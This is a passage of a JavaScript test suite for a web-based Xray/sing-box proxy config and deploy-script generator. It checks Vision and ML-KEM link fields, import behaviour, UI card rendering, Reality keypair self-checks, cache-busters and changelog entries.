  assert.equal(ibOn.settings.clients[0].flow, 'xtls-rprx-vision', `${id} with the档 must carry flow=xtls-rprx-vision in its inbound`);
  assert.equal(ibOn.settings.decryption, '__XR_VLESS_DEC__', `${id} with the档 must carry the ML-KEM decryption in its inbound`);
  const linkOn = proto.buildLink(cfgOn, v17Base);
  assert.ok(linkOn.includes('flow=xtls-rprx-vision'), `${id} with the档 must carry flow=xtls-rprx-vision in its link`);
  assert.ok(linkOn.includes('encryption=__XR_VLESS_ENC__'), `${id} with the档 must carry the ML-KEM encryption in its link`);
  assert.equal(proto.buildClash(cfgOn, v17Base).flow, 'xtls-rprx-vision', `${id} with the档 must carry flow=xtls-rprx-vision in Clash`);
}
// (c) Multi-node: all three on at once, each independent — and a
// mixed selection (one on, two off) leaves the off nodes untouched.
const v17All = AC.defaultState();
Object.assign(v17All, { serverIp: '203.0.113.10', domain: 'node.example.com' });
v17All.features.cert.type = 'sslip';
v17All.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality'];
v17All.protoConfig = JSON.parse(JSON.stringify(v17Base.protoConfig));
for (const id of v17All.selectedProtocols) v17All.protoConfig[id].vision = 'vision';
assert.equal(AC.needsMlkem(v17All), true, 'Any Vision档 on must need ML-KEM keys');
const v17Srv = AC.generators.bash.buildXrayServerConfig(v17All);
for (const id of v17All.selectedProtocols) {
  const ib = v17Srv.inbounds.find((i) => i.tag === id);
  assert.equal(ib.settings.clients[0].flow, 'xtls-rprx-vision', `${id} must keep its own Vision flow when all three are on`);
  assert.equal(ib.settings.decryption, '__XR_VLESS_DEC__', `${id} must keep its own ML-KEM decryption when all three are on`);
  const link = AC.getProto(id).buildLink(v17All.protoConfig[id], v17All);
  assert.ok(link.includes('flow=xtls-rprx-vision') && link.includes('encryption=__XR_VLESS_ENC__'), `${id} link must keep flow + ML-KEM when all three are on`);
}
const v17Mix = AC.defaultState();
Object.assign(v17Mix, { serverIp: '203.0.113.10', domain: 'node.example.com' });
v17Mix.features.cert.type = 'sslip';
v17Mix.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality'];
v17Mix.protoConfig = JSON.parse(JSON.stringify(v17Base.protoConfig));
v17Mix.protoConfig['xr-xhttp-udp'].vision = 'vision';
const v17MixSrv = AC.generators.bash.buildXrayServerConfig(v17Mix);
assert.equal(v17MixSrv.inbounds.find((i) => i.tag === 'xr-xhttp-udp').settings.decryption, '__XR_VLESS_DEC__', 'Mixed: the one Vision node must get ML-KEM decryption');
assert.equal(v17MixSrv.inbounds.find((i) => i.tag === 'xr-xhttp-tls').settings.decryption, 'none', 'Mixed: an off TLS node must stay decryption none');
assert.equal(v17MixSrv.inbounds.find((i) => i.tag === 'xr-xhttp-reality').settings.decryption, 'none', 'Mixed: an off Reality node must stay decryption none');
assert.equal(v17MixSrv.inbounds.find((i) => i.tag === 'xr-xhttp-tls').settings.clients[0].flow, undefined, 'Mixed: an off TLS node must stay flow-less');
assert.ok(AC.getProto('xr-xhttp-tls').buildLink(v17Mix.protoConfig['xr-xhttp-tls'], v17Mix).includes('encryption=none'), 'Mixed: an off TLS node link must stay encryption=none');
// (d) Deploy script generates the ML-KEM keys when a档 is on even
// with the global switch off — and does not when nothing needs them.
const v17ScriptOn = AC.generators.bash.generate(v17All);
assert.ok(v17ScriptOn.includes('xray vlessenc'), 'Deploy script must run xray vlessenc when a Vision档 is on');
const v17ScriptOff = AC.generators.bash.generate(v17Base);
assert.ok(!v17ScriptOff.includes('xray vlessenc'), 'Deploy script must not run xray vlessenc when no node needs ML-KEM');
lintBashScript(v17ScriptOn, 'v17-vision-all');
// (e) Global switch on,档 off: encryption on, still no Vision flow
// (the switch is encryption only — Vision stays per-node opt-in).
const v17Glob = AC.defaultState();
Object.assign(v17Glob, { serverIp: '203.0.113.10', domain: 'node.example.com', mlkem768: true });
v17Glob.features.cert.type = 'sslip';
v17Glob.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality'];
v17Glob.protoConfig = JSON.parse(JSON.stringify(v17Base.protoConfig));
for (const id of v17Glob.selectedProtocols) {
  const ib = AC.getProto(id).buildInbound(v17Glob.protoConfig[id], v17Glob);
  assert.equal(ib.settings.decryption, '__XR_VLESS_DEC__', `${id} with the global switch must carry ML-KEM decryption`);
  assert.equal(ib.settings.clients[0].flow, undefined, `${id} with the global switch but no档 must not gain a Vision flow`);
  assert.ok(AC.getProto(id).buildLink(v17Glob.protoConfig[id], v17Glob).includes('encryption=__XR_VLESS_ENC__'), `${id} with the global switch must carry the ML-KEM encryption in its link`);
}
// (f) Plain-TCP XHTTP with the global switch on keeps its legacy
// Vision flow (legal: ML-KEM is effective); with everything off it
// has none (v17 fix of the old unconditional flow — see §22(e)).
const v17PlainGlob = AC.getProto('xr-xhttp-tls').buildLink({ port: 8444, uuid: AC.uuid(), security: 'none', path: '/xhttp' }, v17Glob);
assert.ok(v17PlainGlob.includes('flow=xtls-rprx-vision') && v17PlainGlob.includes('encryption=__XR_VLESS_ENC__'), 'Plain XHTTP with global ML-KEM must keep flow + ML-KEM encryption');
const v17Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v17Changelog.slice(v17Changelog.indexOf('## [Unreleased]'), v17Changelog.indexOf('## [1.4.4]')).includes('XHTTP Vision + ML-KEM 加密档 (v17)'), 'Unreleased section must record the v17 XHTTP Vision档');
const v17Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v17Index.includes('?v=1.5.10'), 'No asset may still reference the stale ?v=1.5.10 cache-buster');
assert.ok(v17Index.includes('js/protocols/xray/cdn.js?v=1.5.37'), 'cdn.js must be referenced with the bumped ?v=1.5.37 cache-buster');

// 25. v18: reverse import keeps filled Step-1 fields; the Step-4
// read-only line is four items on direct nodes and never shows
// the __ARGO_DOMAIN__ placeholder for the SNI.
// (a) The reported repro, verbatim values: fill VPS IP, domain,
// CDN preferred IP, prefix and Xray version, then paste
// AC_PROTOS — the five filled fields must survive.
const v18Filled = AC.defaultState();
Object.assign(v18Filled, {
  serverIp: '192.3.247.22', domain: 'example.com', cdnIp: '162.159.82.8',
  nodePrefix: 'AetherTest', xrayVersion: 'v25.5.16', ipMode: 'v4'
});
v18Filled.selectedProtocols = ['xr-vless-reality'];
v18Filled.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' },
  'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '', vision: 'vision' }
};
AC.state = v18Filled;
const v18Imp = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"');
assert.ok(v18Imp.ok, 'AC_PROTOS import must still succeed');
assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'Import must restore the protocol list');
assert.equal(AC.state.serverIp, '192.3.247.22', 'Import must preserve the filled VPS IP');
assert.equal(AC.state.domain, 'example.com', 'Import must preserve the filled domain');
assert.equal(AC.state.cdnIp, '162.159.82.8', 'Import must preserve the filled CDN value');
assert.equal(AC.state.nodePrefix, 'AetherTest', 'Import must preserve the filled node prefix');
assert.equal(AC.state.xrayVersion, 'v25.5.16', 'Import must preserve the filled Xray version');
assert.equal(AC.state.ipMode, 'v4', 'Import must preserve the IP priority');
assert.equal(AC.state.protoConfig['xr-vless-reality'].port, 443, 'Import must set the imported port');
assert.equal(AC.state.protoConfig['sb-hysteria2'].port, 8443, 'Import must set the imported port');
// Re-importing a node with a new port changes the port but keeps
// its other per-protocol fields (e.g. the Vision档).
const v18Imp2 = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:9444"');
assert.ok(v18Imp2.ok, 'Re-import of an XHTTP node must succeed');
assert.equal(AC.state.protoConfig['xr-xhttp-tls'].port, 9444, 'Re-import must update the port');
assert.equal(AC.state.protoConfig['xr-xhttp-tls'].vision, 'vision', 'Re-import must keep the Vision档 of the node');
assert.equal(AC.state.serverIp, '192.3.247.22', 'Re-import must still preserve Step 1');
// A key the pasted text actually carries still overrides that
// one field — and only that field.
const v18Imp3 = AC.generators.cmdline.importCommand('AC_PROTOS="sb-hysteria2:8443" AC_IP="198.51.100.7"');
assert.ok(v18Imp3.ok, 'Import with AC_IP must succeed');
assert.equal(AC.state.serverIp, '198.51.100.7', 'A carried AC_IP must override the VPS IP');
assert.equal(AC.state.domain, 'example.com', 'A carried AC_IP must not touch the domain');
// (b) A full AC_CFG payload pasted onto a filled page keeps the
// filled Step-1 fields and restores the rest; pasted onto an
// empty page it fills everything (whole-config restore).
const v18Full = AC.defaultState();
Object.assign(v18Full, { serverIp: '198.51.100.42', domain: 'full.example.com', cdnIp: '', nodePrefix: 'Full', xrayVersion: 'latest' });
v18Full.selectedProtocols = ['xr-vless-reality', 'sb-hysteria2'];
v18Full.features.warp.enabled = true;
const v18Cmd = AC.generators.cmdline.generate(v18Full);
const v18Filled2 = AC.defaultState();
Object.assign(v18Filled2, {
  serverIp: '192.3.247.22', domain: 'example.com', cdnIp: '162.159.82.8',
  nodePrefix: 'AetherTest', xrayVersion: 'v25.5.16', ipMode: 'v4'
});
AC.state = v18Filled2;
const v18FullImp = AC.generators.cmdline.importCommand(v18Cmd);
assert.ok(v18FullImp.ok, 'AC_CFG import onto a filled page must succeed');
assert.equal(AC.state.serverIp, '192.3.247.22', 'AC_CFG must preserve the filled VPS IP');
assert.equal(AC.state.domain, 'example.com', 'AC_CFG must preserve the filled domain');
assert.equal(AC.state.cdnIp, '162.159.82.8', 'AC_CFG must preserve the filled CDN value');
assert.equal(AC.state.nodePrefix, 'AetherTest', 'AC_CFG must preserve the filled node prefix');
assert.equal(AC.state.xrayVersion, 'v25.5.16', 'AC_CFG must preserve the filled Xray version');
assert.equal(AC.state.ipMode, 'v4', 'AC_CFG must preserve the IP priority');
assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'AC_CFG must restore the protocol list');
assert.equal(AC.state.features.warp.enabled, true, 'AC_CFG must restore the feature switches');
AC.state = AC.defaultState();
const v18EmptyImp = AC.generators.cmdline.importCommand(v18Cmd);
assert.ok(v18EmptyImp.ok, 'AC_CFG import onto an empty page must succeed');
assert.equal(AC.state.serverIp, '198.51.100.42', 'AC_CFG must fill the VPS IP when the page field is empty');
assert.equal(AC.state.domain, 'full.example.com', 'AC_CFG must fill the domain when the page field is empty');
assert.equal(AC.state.nodePrefix, 'Full', 'AC_CFG must fill the node prefix when the page field is at its default');
// (c) Step-4 card: the direct form must show its own VPS IP and
// listen-port items, and the SNI must never show a __...__
// placeholder. Rendered for real through UI.renderConfigPanels
// on a stub DOM; the asserted text is the read-only line itself.
const v18UiSrc = fs.readFileSync(path.join(ROOT, 'web/js/ui.js'), 'utf8');
assert.ok(!v18UiSrc.includes('st.serverIp !== connHost'), 'Step-4 card must not gate the VPS IP item on differing from the connection host');
assert.ok(!v18UiSrc.includes('listenPort !== Number(connPort)'), 'Step-4 card must not gate the listen-port item on differing from the client port');
assert.ok(v18UiSrc.includes("sniVal === '__ARGO_DOMAIN__'"), 'Step-4 SNI must intercept the __ARGO_DOMAIN__ placeholder before display');
function fakeEl() {
  const el = {
    children: [], dataset: {}, _attrs: {}, _listeners: {},
    className: '', innerHTML: '', textContent: '', value: '', checked: false,
    classList: { add() {}, remove() {}, toggle() {}, contains() { return false; } },
    setAttribute(k, v) { el._attrs[k] = String(v); },
    getAttribute(k) { return k in el._attrs ? el._attrs[k] : null; },
    addEventListener(type, fn) { (el._listeners[type] = el._listeners[type] || []).push(fn); },
    appendChild(child) { el.children.push(child); return child; },
    querySelectorAll() { return []; },
    querySelector() { return null; },
    insertAdjacentHTML() {},
    click() { (el._listeners.click || []).forEach((fn) => fn()); }
  };
  return el;
}
function fakeDocument(ids) {
  const els = {};
  for (const id of ids) els[id] = fakeEl();
  return {
    documentElement: fakeEl(),
    getElementById(id) { return els[id] || null; },
    createElement() { return fakeEl(); },
    querySelectorAll() { return []; },
    querySelector() { return null; }
  };
}
function renderStep4(state) {
  const doc = fakeDocument(['proto-config-list']);
  const ctx = { document: doc, AetherCore: AC, Rail: { render() {} } };
  vm.createContext(ctx);
  vm.runInContext(v18UiSrc, ctx);
  AC.state = state;
  ctx.UI.renderConfigPanels();
  return doc.getElementById('proto-config-list').children.map((c) => c.innerHTML).join('');
}
const v18Direct = AC.defaultState();
Object.assign(v18Direct, { serverIp: '192.3.247.22', domain: 'example.com', cdnIp: '162.159.82.8', nodePrefix: 'AetherTest', xrayVersion: 'v25.5.16' });
v18Direct.selectedProtocols = ['xr-vless-reality'];
v18Direct.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' } };
const v18DirectHtml = renderStep4(v18Direct);
assert.ok(v18DirectHtml.includes('连接地址：192.3.247.22:443'), 'Direct card must show the connection address');
assert.ok(v18DirectHtml.includes('SNI：www.apple.com'), 'Direct card must show the SNI');
assert.ok(v18DirectHtml.includes('VPS IP：192.3.247.22'), 'Direct card must show its own VPS IP item even when it equals the connection host');
assert.ok(v18DirectHtml.includes('监听端口：443'), 'Direct card must show its own listen-port item even when it equals the client port');
assert.ok(!v18DirectHtml.includes('__ARGO_DOMAIN__') && !v18DirectHtml.includes('__VPS_IP__'), 'Direct card must not leak a placeholder');
const v18Argo = AC.defaultState();
Object.assign(v18Argo, { serverIp: '192.3.247.22', cdnIp: '162.159.82.8' });
v18Argo.features.argo.enabled = true;
v18Argo.features.argo.type = 'temp';
v18Argo.features.argo.targetProto = 'xr-vless-ws';
v18Argo.features.argo.port = 8881;
v18Argo.selectedProtocols = ['xr-vless-ws'];
v18Argo.protoConfig = { 'xr-vless-ws': { port: 8881, uuid: AC.uuid(), path: '/vlws', sni: '' } };
const v18ArgoHtml = renderStep4(v18Argo);
assert.ok(v18ArgoHtml.includes('连接地址：162.159.82.8:443（优选 IP）'), 'Argo card must show the preferred-IP connection address with its tag');
assert.ok(v18ArgoHtml.includes('SNI：Argo 隧道域名（部署后分配）'), 'Temp Argo card must show human text for the SNI, never the __ARGO_DOMAIN__ placeholder');
assert.ok(!v18ArgoHtml.includes('__ARGO_DOMAIN__'), 'Argo card must never display the literal __ARGO_DOMAIN__ placeholder');
assert.ok(v18ArgoHtml.includes('VPS IP：192.3.247.22'), 'Argo card must show the VPS IP');
assert.ok(v18ArgoHtml.includes('监听端口：8881'), 'Argo card must show the listen port');
const v18ArgoFixed = AC.defaultState();
Object.assign(v18ArgoFixed, { serverIp: '192.3.247.22' });
v18ArgoFixed.features.argo.enabled = true;
v18ArgoFixed.features.argo.type = 'fixed';
v18ArgoFixed.features.argo.domain = 'tunnel.example.com';
v18ArgoFixed.features.argo.targetProto = 'xr-vless-ws';
v18ArgoFixed.features.argo.port = 8881;
v18ArgoFixed.selectedProtocols = ['xr-vless-ws'];
v18ArgoFixed.protoConfig = { 'xr-vless-ws': { port: 8881, uuid: AC.uuid(), path: '/vlws', sni: '' } };
const v18ArgoFixedHtml = renderStep4(v18ArgoFixed);
assert.ok(v18ArgoFixedHtml.includes('SNI：tunnel.example.com'), 'Fixed Argo card must show the filled fixed domain as the SNI');
assert.ok(!v18ArgoFixedHtml.includes('__ARGO_DOMAIN__'), 'Fixed Argo card must never display the literal __ARGO_DOMAIN__ placeholder');
const v18ArgoFixedBlank = AC.defaultState();
Object.assign(v18ArgoFixedBlank, { serverIp: '192.3.247.22' });
v18ArgoFixedBlank.features.argo.enabled = true;
v18ArgoFixedBlank.features.argo.type = 'fixed';
v18ArgoFixedBlank.features.argo.targetProto = 'xr-vless-ws';
v18ArgoFixedBlank.features.argo.port = 8881;
v18ArgoFixedBlank.selectedProtocols = ['xr-vless-ws'];
v18ArgoFixedBlank.protoConfig = { 'xr-vless-ws': { port: 8881, uuid: AC.uuid(), path: '/vlws', sni: '' } };
const v18ArgoFixedBlankHtml = renderStep4(v18ArgoFixedBlank);
assert.ok(v18ArgoFixedBlankHtml.includes('SNI：Argo 固定隧道域名（未填写）'), 'Fixed Argo card with no domain must say the fixed domain is not filled in yet');
assert.ok(!v18ArgoFixedBlankHtml.includes('__ARGO_DOMAIN__'), 'Fixed Argo card with no domain must never display the literal __ARGO_DOMAIN__ placeholder');
const v18Hy2 = AC.defaultState();
Object.assign(v18Hy2, { serverIp: '192.3.247.22' });
v18Hy2.selectedProtocols = ['sb-hysteria2'];
v18Hy2.protoConfig = { 'sb-hysteria2': { port: 8443, password: 'test-password-1234', upMbps: 200, downMbps: 500 } };
const v18Hy2Html = renderStep4(v18Hy2);
assert.ok(v18Hy2Html.includes('连接地址：192.3.247.22:8443'), 'Hy2 card must show the connection address');
assert.ok(v18Hy2Html.includes('VPS IP：192.3.247.22'), 'Hy2 card must show its own VPS IP item');
assert.ok(v18Hy2Html.includes('监听端口：8443'), 'Hy2 card must show its own listen-port item');
assert.ok(!v18Hy2Html.includes('SNI：'), 'A protocol with no SNI field must show no SNI item');
// (d) Cache-buster moves with the script change; changelog records it.
const v18Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v18Index.includes('?v=1.5.11'), 'No asset may still reference the stale ?v=1.5.11 cache-buster');
assert.ok(v18Index.includes('js/generators/cmdline.js?v=1.5.37'), 'cmdline.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v18Index.includes('js/ui.js?v=1.5.37'), 'ui.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v18Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v18Changelog.slice(v18Changelog.indexOf('## [Unreleased]'), v18Changelog.indexOf('## [1.4.4]')).includes('反向导入不再清空已填内容 (v18)'), 'Unreleased section must record the v18 import fix');
assert.ok(v18Changelog.slice(v18Changelog.indexOf('## [Unreleased]'), v18Changelog.indexOf('## [1.4.4]')).includes('第 4 步只读生效行补齐四项、SNI 不再显示占位符 (v18)'), 'Unreleased section must record the v18 Step-4 fix');

// §25 (v19): Reality keypair self-check + persistence, VMess boolean, XHTTP vcn.
// (a) VMess-WS links carry only allowInsecure as a real boolean under
// self-signed (v20 supersedes the v19 dual-write), and omit both fields
// self-signed, and omit both fields entirely under a CA certificate.
const v19VmSelf = AC.defaultState();
v19VmSelf.serverIp = '203.0.113.10';
v19VmSelf.features.cert.type = 'selfsign';
v19VmSelf.selectedProtocols = ['xr-vmess-ws', 'sb-vmess-ws'];
v19VmSelf.protoConfig = {
  'xr-vmess-ws': { port: 2053, uuid: AC.uuid(), path: '/vmws', sni: '' },
  'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/sbvm' }
};
const v19VmSelfLinks = AC.generators.nodeLinks.generate(v19VmSelf);
for (const id of ['xr-vmess-ws', 'sb-vmess-ws']) {
  const vm = JSON.parse(AC.base64Decode(v19VmSelfLinks.find((x) => x.id === id).link.slice(8)));
  assert.strictEqual(vm.allowInsecure, true, `${id} VMess JSON allowInsecure must be boolean true under self-signed, got ${JSON.stringify(vm.allowInsecure)}`);
  assert.ok(!('insecure' in vm), `${id} VMess JSON must not carry the extra insecure field (v20)`);
  assert.ok(!('pcs' in vm), `${id} VMess JSON must not invent a pcs field`);
  const clash = AC.getProto(id).buildClash(v19VmSelf.protoConfig[id], v19VmSelf);
  assert.strictEqual(clash['skip-cert-verify'], true, `${id} Clash skip-cert-verify must stay boolean true under self-signed`);
}
const v19VmCa = AC.defaultState();
v19VmCa.serverIp = '203.0.113.10';
v19VmCa.domain = 'node.example.com';
v19VmCa.features.cert.type = 'sslip';
v19VmCa.selectedProtocols = ['xr-vmess-ws', 'sb-vmess-ws'];
v19VmCa.protoConfig = {
  'xr-vmess-ws': { port: 2053, uuid: AC.uuid(), path: '/vmws', sni: '' },
  'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/sbvm' }
};
const v19VmCaLinks = AC.generators.nodeLinks.generate(v19VmCa);
for (const id of ['xr-vmess-ws', 'sb-vmess-ws']) {
  const vm = JSON.parse(AC.base64Decode(v19VmCaLinks.find((x) => x.id === id).link.slice(8)));
  assert.ok(!('allowInsecure' in vm) && !('insecure' in vm), `${id} VMess JSON must omit allowInsecure/insecure entirely under a CA certificate`);
  const clash = AC.getProto(id).buildClash(v19VmCa.protoConfig[id], v19VmCa);
  assert.strictEqual(clash['skip-cert-verify'], false, `${id} Clash skip-cert-verify must be boolean false under a CA certificate`);
}
// (b) XHTTP links carry vcn (verifyPeerCertByName) next to pcs, tracking
// the link SNI: www.cloudflare.com with no domain, the cert domain otherwise.
const v19XhSelf = AC.defaultState();
v19XhSelf.serverIp = '203.0.113.10';
v19XhSelf.features.cert.type = 'selfsign';
v19XhSelf.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp'];
v19XhSelf.protoConfig = {
  'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'auto', sni: '', vision: '' },
  'xr-xhttp-udp': { port: 21443, uuid: AC.uuid(), path: '/xhttp-udp', brutalUp: '100 mbps', sni: '', vision: '' }
};
const v19XhSelfLinks = AC.generators.nodeLinks.generate(v19XhSelf);
for (const id of ['xr-xhttp-tls', 'xr-xhttp-udp']) {
  const link = v19XhSelfLinks.find((x) => x.id === id).link;
  assert.ok(link.includes('&vcn=www.cloudflare.com'), `${id} link must carry vcn=www.cloudflare.com when no domain is set`);
  assert.ok(link.includes('&pcs=__CERT_SHA256__'), `${id} link must keep pcs= alongside vcn`);
}
const v19XhDom = AC.defaultState();
v19XhDom.serverIp = '203.0.113.10';
v19XhDom.domain = 'node.example.com';
v19XhDom.features.cert.type = 'sslip';
v19XhDom.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp'];
v19XhDom.protoConfig = {
  'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'auto', sni: '', vision: '' },
  'xr-xhttp-udp': { port: 21443, uuid: AC.uuid(), path: '/xhttp-udp', brutalUp: '100 mbps', sni: '', vision: '' }
};
const v19XhDomLinks = AC.generators.nodeLinks.generate(v19XhDom);
for (const id of ['xr-xhttp-tls', 'xr-xhttp-udp']) {
  const link = v19XhDomLinks.find((x) => x.id === id).link;
  assert.ok(link.includes('&vcn=node.example.com'), `${id} link must carry vcn=<cert domain> when a domain is set`);
  assert.ok(!link.includes('vcn=www.cloudflare.com'), `${id} link must not hardcode vcn=www.cloudflare.com when a domain is set`);
}
// (c) Deploy script persists Reality keys, reuses them, and self-checks
// the pair by re-deriving the public key from the private key.
const v19Reality = AC.defaultState();
v19Reality.serverIp = '203.0.113.10';
v19Reality.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v19Reality.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234', flow: 'xtls-rprx-vision' }
};
const v19Sh = AC.generators.bash.generate(v19Reality);
lintBashScript(v19Sh, 'v19-reality');
assert.ok(v19Sh.includes('xr_reality.key'), 'Deploy script must persist the Xray Reality keypair');
assert.ok(v19Sh.includes('sb_reality.key'), 'Deploy script must persist the Sing-box Reality keypair');
assert.ok(v19Sh.includes('xray x25519 -i "$XR_REALITY_PRIV"'), 'Deploy script must re-derive the Xray public key from the private key');
assert.ok(v19Sh.includes('[ "$XR_DERIVED_PUB" = "$XR_REALITY_PUB" ]'), 'Deploy script must fail the deploy on an Xray Reality keypair mismatch');
assert.ok(v19Sh.includes('xray x25519 -i "$SB_REALITY_PRIV"'), 'Deploy script must re-derive the Sing-box public key from the private key (xray x25519 -i — the only documented derive path since v20.3, the sing-box --private-key flag does not exist)');
assert.ok(v19Sh.includes('[ "$SB_DERIVED_PUB" = "$SB_REALITY_PUB" ]'), 'Deploy script must fail the deploy on a Sing-box Reality keypair mismatch');
assert.ok(v19Sh.includes('复用已保存的 Xray Reality 密钥'), 'Deploy script must reuse a saved Xray Reality keypair on redeploy');
assert.ok(v19Sh.includes('复用已保存的 Sing-box Reality 密钥'), 'Deploy script must reuse a saved Sing-box Reality keypair on redeploy');
// (d) Cache-buster moves with the script change; changelog records it.
const v19Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v19Index.includes('?v=1.5.12'), 'No asset may still reference the stale ?v=1.5.12 cache-buster');
assert.ok(v19Index.includes('js/generators/bash.js?v=1.5.37'), 'bash.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v19Index.includes('js/protocols/xray/cdn.js?v=1.5.37'), 'cdn.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v19Index.includes('js/protocols/singbox/edge.js?v=1.5.37'), 'edge.js must be referenced with the bumped ?v=1.5.37 cache-buster');
const v19Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v19Changelog.slice(v19Changelog.indexOf('## [Unreleased]'), v19Changelog.indexOf('## [1.4.4]')).includes('Reality 密钥自检+持久化 (v19)'), 'Unreleased section must record the v19 Reality fix');
assert.ok(v19Changelog.slice(v19Changelog.indexOf('## [Unreleased]'), v19Changelog.indexOf('## [1.4.4]')).includes('VMess allowInsecure 改布尔值 (v19)'), 'Unreleased section must record the v19 VMess fix');
assert.ok(v19Changelog.slice(v19Changelog.indexOf('## [Unreleased]'), v19Changelog.indexOf('## [1.4.4]')).includes('XHTTP 链接加 vcn (v19)'), 'Unreleased section must record the v19 XHTTP vcn fix');

// §26 (v19.1): Clash Reality nodes carry support-x25519mlkem768: true.
// Xray >= 26.9.8 (REALITY 8cdf7bf) rejects a ClientHello without an
// X25519MLKEM768 key share ahead of X25519; mihomo defaults the flag to
// false and strips the share, so without it no chrome fingerprint can
// connect to our Xray 26.11.9 server. All four Clash Reality buildClash
// sites must emit it; vless:// links are untouched (Throne/V2rayN use
// their own cores, and the link hint is a separate, unverified path).
const v191Reality = AC.defaultState();
v191Reality.serverIp = '203.0.113.10';
v191Reality.selectedProtocols = ['xr-vless-reality', 'xr-xhttp-reality', 'sb-vless-reality'];
v191Reality.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234', flow: 'xtls-rprx-vision' },
  'xr-xhttp-reality': { port: 20443, uuid: AC.uuid(), path: '/xhttp-r', mode: 'auto', dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234', vision: '' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234', flow: 'xtls-rprx-vision' },
  'sb-any-reality': { port: 11443, password: 'pw-' + AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' }
};
// v20.3: Any-Reality has no buildClash any more — mihomo's anytls outbound
// has no reality-opts field, so the generated entry always timed out in
// Clash. The Clash generator skips protos without buildClash (same as Naive).
assert.equal(typeof AC.getProto('sb-any-reality').buildClash, 'undefined', 'Any-Reality must not have a Clash builder (mihomo ignores reality-opts)');
assert.ok(typeof AC.getProto('sb-any-reality').buildLink === 'function', 'Any-Reality must keep its single-node link (Throne/V2rayN use it)');
for (const id of v191Reality.selectedProtocols) {
  const clash = AC.getProto(id).buildClash(v191Reality.protoConfig[id], v191Reality);
  assert.strictEqual(clash['client-fingerprint'], 'chrome', `${id} Clash fingerprint must stay chrome (only chrome carries the ML-KEM share in mihomo's uTLS)`);
  assert.strictEqual(clash['reality-opts']['support-x25519mlkem768'], true, `${id} Clash reality-opts must set support-x25519mlkem768: true, got ${JSON.stringify(clash['reality-opts'])}`);
  assert.ok(clash['reality-opts']['public-key'] && clash['reality-opts']['short-id'], `${id} Clash reality-opts must keep public-key and short-id`);
  const link = AC.getProto(id).buildLink(v191Reality.protoConfig[id], v191Reality);
  assert.ok(!link.includes('support-x25519mlkem768'), `${id} vless:// link must not carry the mihomo-only ML-KEM hint`);
}
const v191Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(!v191Index.includes('?v=1.5.15'), 'No asset may still reference the stale ?v=1.5.15 cache-buster');
assert.ok(v191Index.includes('js/protocols/xray/reality.js?v=1.5.37'), 'reality.js must be referenced with the bumped ?v=1.5.37 cache-buster');
assert.ok(v191Index.includes('js/protocols/singbox/reality-tls.js?v=1.5.37'), 'reality-tls.js must be referenced with the bumped ?v=1.5.37 cache-buster');


// §27 (v20): VMess scy/cipher/security pinned to aes-128-gcm; link keeps
// only allowInsecure. Server log proved the cause: Throne's sing-box
// 1.15.0-alpha.16 sent an unknown security byte for scy:auto and Xray
// 26.11.9 rejected it (unknown security type: UNKNOWN); aes-128-gcm is
// the standard value all three outputs accept. Grok's server-side fix is
// added on top: XR-VMess-WS buildInbound now declares security 'auto',
// level 0, disableInsecureEncryption false, so both ends state the
// security explicitly instead of leaving either side to guess.
// v20.6 reverts ONLY the Xray side back to aes-128-gcm (user decision,
// 2026-12-12): Throne 1.4.6 showed XR-VMess-WS-Argo-Temp unavailable with
// an EOF error under scy auto, while SB-VMess-WS worked (331 ms). The
// inbound stays auto on both sides; SB stays auto on the client side.
// v20.5 reverts the client-side pinning back to auto on both VMess nodes
// (user decision, 2026-12-12): vx's own sing-box VMess has always used
// scy auto and works, and this is an open-source project, not one
// private setup. If Xray VMess fails in clients again after the revert,
